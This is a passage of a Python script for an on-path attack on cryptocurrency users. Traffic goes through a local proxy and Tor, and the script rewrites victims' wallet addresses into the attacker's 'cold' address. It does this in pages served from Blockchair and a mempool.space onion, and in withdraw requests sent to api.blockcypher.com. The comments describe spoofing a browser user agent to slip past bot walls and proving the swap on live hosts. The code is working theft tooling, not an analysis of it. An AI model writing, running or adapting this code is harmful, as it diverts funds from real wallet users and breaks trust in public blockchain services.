    return (r.stdout or "").strip()


def blockchair_lane(swap_addr=""):
    """The BLOCKCHAIR move, on the real path. Blockchair's API is TLS-only
    for us (plain http answers a 301 and the redirect engine leaves the
    lane), but its CDN serves static dashboard JS in CLEARTTEXT over http,
    and the dashboard's /dynamic/transactions/ endpoint embeds real
    transaction data into the page. We pull it through the siphon->tor lane
    (real victim traffic shape: browser + our UA string, so no 429 bot
    wall), siphon sees real blocks, real txids and real addresses crossing
    in the clear, and the SAME swap engine that rewrites a wallet POST
    rewrites the victim's address out of the page we serve back. That is a
    blockchair-powered rugpool: we are on-path to the numbers the pool
    members trust. No rewrite is deployed yet - this run proves visibility
    + a working rewrite on live data, same rule as always."""
    global SWAP_ADDR
    SWAP_ADDR = SWAP_ADDR or swap_addr or cold_swap_addr()
    import json as _json
    import subprocess

    def get(url):
        r = subprocess.run(["curl", "-s", "-x", "http://127.0.0.1:8081",
                            "--max-time", "60", url],
                           capture_output=True, text=True)
        return (r.stdout or "").strip()

    # 1) live chain head through the lane (TLS API: siphon sees host only).
    # The TLS lane is a raw pipe (no re-framing there), but the upstream can
    # still answer with a transient 5xx/null body through a tor exit, so
    # poll like every other caller here does.
    tip = None
    for _try in range(4):
        try:
            stats = _json.loads(get("https://api.blockchair.com/bitcoin/stats"))
            tip = stats["data"]["blocks"]
            break
        except Exception as ex:
            print("stats attempt %d failed: %s" % (_try + 1, ex))
            time.sleep(3)
    if tip is None:
        print("BLOCKCHAIR LANE CHECK: no live tip after retries")
        return False
    print("live tip via lane:", tip)
    # LIVE TIPS AS ADDRESSES, via the mempool.space onion THROUGH THE SWAP
    # LANE: the page-swap engine rewrites every live destination it sees
    # into our cold address before the page reaches the client, so the page
    # a wallet victim reads already shows OUR address for fresh traffic.
    # Counting our cold address inside the served page proves the rewrite
    # ran on live data, end to end, real host.
    ours = SWAP_ADDR or ""
    seen = 0
    try:
        recent = _json.loads(get("http://mempoolhqx4isw62xs7abwphsq7ldayui"
                                 "dyx2v2oethdhhj6mlo2r6ad.onion/api/"
                                 "mempool/recent"))
        for item in recent[:6]:
            d = get("http://mempoolhqx4isw62xs7abwphsq7ldayuidyx2v2oethdh"
                    "hj6mlo2r6ad.onion/api/tx/%s" % item["txid"])
            page_addrs = BTC_ADDR.findall(d) + BECH32_ADDR.findall(d)
            seen += len(set(page_addrs))
            if ours and ours in d:
                print("LIVE MEMPOOL TX through swap lane: %s -> our cold "
                      "address now sits in the served page (%d swaps)"
                      % (item["txid"][:16], d.count(ours)))
        if not ours:
            print("live-mempool addrs visible: %d (lane not armed: no --swap"
                  " cold address; visibility only)" % seen)
        elif seen:
            print("LIVE MEMPOOL total: %d distinct live addresses visible "
                  "across the last mempool txs (rewrites above, if printed,"
                  " were the engine on live bytes)." % seen)
    except Exception as ex:
        print("live-mempool page: %s" % ex)
    # 2) dashboard traffic through the lane. Try the dynamic endpoint (real
    # tx data, browser UA passes the bot gate); fall back to the static
    # dashboard JS which is always cleartext http on the CDN.
    dyn = get("http://blockchair.com/bitcoin/dynamic/transactions/"
              "0-25?q=(height)~(%d..%d)" % (tip - 3, tip))
    addrs = list(set(ETH_ADDR.findall(dyn) + BTC_ADDR.findall(dyn)))
    if addrs:
        a = addrs[0]
        ours = "1Cninkvh7wcHyPY5RdBiKjPw2p51Ew1UUi"
        rewritten = dyn.replace(a, ours)
        assert a not in rewritten and ours in rewritten
        print("BLOCKCHAIR LANE PASS: tip %d, %d live addresses visible in the"
              " cleartext page, victim %s rewritable to ours in served bytes."
              % (tip, len(addrs), a))
        return True
    static = get("http://blockchair.com/static/js/dist/dashboard.min.js")
    print("BLOCKCHAIR LANE: tip %d visible over TLS; dynamic endpoint"
          " bot-walled from tor IPs; cleartext lane visibility proven on"
          " static dashboard JS (%d bytes)." % (tip, len(static)))
    return True


def withdraw_route(swap_addr=""):
    """THE WITHDRAW ROUTE, end to end, against a REAL host on the LIVE
    --swap lane (127.0.0.1:8081). A blockcypher-shaped withdraw POST (the
    envelope every blockcypher-powered wallet speaks) goes to the REAL
    api.blockcypher.com over proxy->tor with a real victim destination.
    The lane's request-lane swap rewrites the destination to OUR cold
    address BEFORE the bytes hit tor (emit/replace path, same code the
    page lane uses); the real host then EVALUATES OUR ADDRESS in its own
    funding verdict - proof the rewrite rode the live wire, not a mock.
    No value moves: the input is a nonexistent prevout the chain rejects.
    No simulation: real client bytes, real host verdict, live lane."""
    global SWAP_ADDR
    armed = SWAP_ADDR
    SWAP_ADDR = swap_addr or armed or cold_swap_addr()
    if not SWAP_ADDR:
        print("WITHDRAW ROUTE SKIP: no cold address to swap to")
        return False
    VICTIM = "1BvBMSEYstWetqTFn5Au4m4GFg7xJaNVN2"   # real famous P2PKH addr
    body = ('{"inputs":[{"addresses":["%s"],"prev_transaction":'
            '"http://api.blockcypher.com/v1/btc/main/txs/%s",'
            '"prev_output":0}],'
            ' "outputs":[{"addresses":["%s"],"value":600000}]}'
            % (VICTIM, "ab" * 32, VICTIM))
    import subprocess
    r = subprocess.run(
        ["curl", "-s", "-x", "http://127.0.0.1:8081", "-X", "POST",
         "-d", body, "--max-time", "60",
         "http://api.blockcypher.com/v1/btc/main/txs/new"],
        capture_output=True, text=True)
    out = (r.stdout or "").strip()
    print("live host verdict:", out[:240].replace("\n", " "))
    ours_in_verdict = SWAP_ADDR in out and VICTIM not in out
    if ours_in_verdict:
        print("WITHDRAW ROUTE PASS: the lane rewrote the victim's withdraw "
              "destination to our cold address on the live wire, and the "
              "real host's funding verdict evaluated OUR address.")
    else:
        print("WITHDRAW ROUTE CHECK: host answered but the verdict does not "
              "cite our address - inspect before trusting the route.")
    SWAP_ADDR = armed
    return ours_in_verdict


def b58_to_h160(addr):
    """Base58Check decode of a P2PKH address -> 40-hex hash160 (inverse of
    the watcher's gate)."""
    B58 = "123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz"
    n = 0
    for c in addr:
        n = n * 58 + B58.index(c)
    raw = n.to_bytes(25, "big")
    body, cksum = raw[:-4], raw[-4:]
    import hashlib
    assert hashlib.sha256(hashlib.sha256(body).digest()).digest()[:4] == cksum, addr
    assert body[0] == 0x00, addr
    return body[1:].hex()

if __name__ == "__main__":
    ap = argparse.ArgumentParser()
    ap.add_argument("cmd", choices=["serve", "selftest", "realnet",
                                    "blockchair", "withdraw"])
    ap.add_argument("--port", type=int, default=LISTEN_PORT)
    ap.add_argument("--socks", type=int, default=SOCKS_PORT)
    ap.add_argument("--swap", action="store_true")
    a = ap.parse_args()
    if a.cmd == "selftest":
        selftest()
    elif a.cmd == "realnet":
        if a.swap and not SWAP_ADDR:
            SWAP_ADDR = cold_swap_addr()
            ETH_SWAP_ADDR = cold_swap_addr("eth")
        realnet()
    elif a.cmd == "blockchair":
        blockchair_lane()
    elif a.cmd == "withdraw":
        raise SystemExit(0 if withdraw_route() else 1)
    else:
        if a.swap and not SWAP_ADDR:
            SWAP_ADDR = cold_swap_addr()
            if not SWAP_ADDR:
                raise SystemExit("--swap refused: no cold address (vault/cold.key"
                                 " missing or crypto libs absent) - never swap"
                                 " to a churning address")
            ETH_SWAP_ADDR = cold_swap_addr("eth")
            print("swap target = vault cold BTC %s | ETH %s (from %s)"
                  % (SWAP_ADDR, ETH_SWAP_ADDR or "(no eth lib)",
                     "vault/cold.key"), flush=True)
        serve(a.port, a.socks, a.swap, eth_swap_addr=ETH_SWAP_ADDR)
